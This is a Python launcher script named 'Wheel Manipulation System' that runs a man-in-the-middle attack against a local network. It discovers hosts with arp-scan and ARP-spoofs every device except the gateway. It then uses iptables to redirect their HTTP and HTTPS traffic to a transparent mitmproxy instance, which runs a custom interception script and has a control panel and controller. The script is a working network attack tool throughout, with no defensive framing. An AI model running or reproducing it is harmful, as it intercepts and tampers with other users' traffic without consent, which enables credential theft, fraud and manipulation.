import subprocess
import sys
import os
import time


def scan_network():
    print("Scanning network for devices...")
    result = subprocess.run(['arp-scan', '--localnet'], capture_output=True, text=True)
    devices = []
    for line in result.stdout.splitlines():
        if '\t' in line:
            ip = line.split('\t')[0]
            if ip.count('.') == 3:
                devices.append(ip)
    return devices


def get_gateway():
    result = subprocess.run(['ip', 'route'], capture_output=True, text=True)
    for line in result.stdout.splitlines():
        if line.startswith('default'):
            return line.split()[2]
    return None


def auto_arp_spoof(devices, gateway, local_ip):
    print("Starting ARP spoofing for all devices except gateway and self...")
    procs = []
    for ip in devices:
        if ip == gateway or ip == local_ip:
            continue
        print(f"ARP spoofing {ip}")
        proc = subprocess.Popen(['sudo', 'arpspoof', '-i', 'ens33', '-t', ip, gateway])
        procs.append(proc)
    return procs


def setup_iptables():
    print("Setting up iptables for transparent proxy...")
    subprocess.run(['sudo', 'iptables', '-t', 'nat', '-A', 'PREROUTING', '-i', 'ens33', '-p', 'tcp', '--dport', '80', '-j', 'REDIRECT', '--to-port', '8080'])
    subprocess.run(['sudo', 'iptables', '-t', 'nat', '-A', 'PREROUTING', '-i', 'ens33', '-p', 'tcp', '--dport', '443', '-j', 'REDIRECT', '--to-port', '8080'])


def main():
    print("Starting Wheel Manipulation System...")

    local_ip = subprocess.getoutput("hostname -I").split()[0]
    gateway = get_gateway()
    devices = scan_network()
    arp_procs = auto_arp_spoof(devices, gateway, local_ip)
    setup_iptables()

    # Start HTTP server for control panel
    http_server = subprocess.Popen(
        [sys.executable, "-m", "http.server", "8000", "--directory", "control-panel"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )
    print("Started HTTP server on port 8000 (serving ./control-panel)")

    # Start controller (WebSocket server)
    controller = subprocess.Popen(
        [sys.executable, "mitm-proxy/controller.py"],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )
    print("Started controller on port 8002")

    # Start mitmproxy in transparent mode
    mitm = subprocess.Popen(
        [
            "mitmdump",
            "--mode", "transparent",
            "--showhost",
            "-s", "mitm-proxy/mitm.py",
            "--ssl-insecure"
        ],
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE
    )
    print("Started mitmproxy in transparent mode (port 8080)")

    print("\nSystem is running!")
    print("Control Panel: http://localhost:8000/")
    print("\nPress Ctrl+C to stop all services")

    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\nShutting down services...")
        mitm.terminate()
        controller.terminate()
        http_server.terminate()
        for proc in arp_procs:
            proc.terminate()
        print("All services stopped")


if __name__ == "__main__":
    main()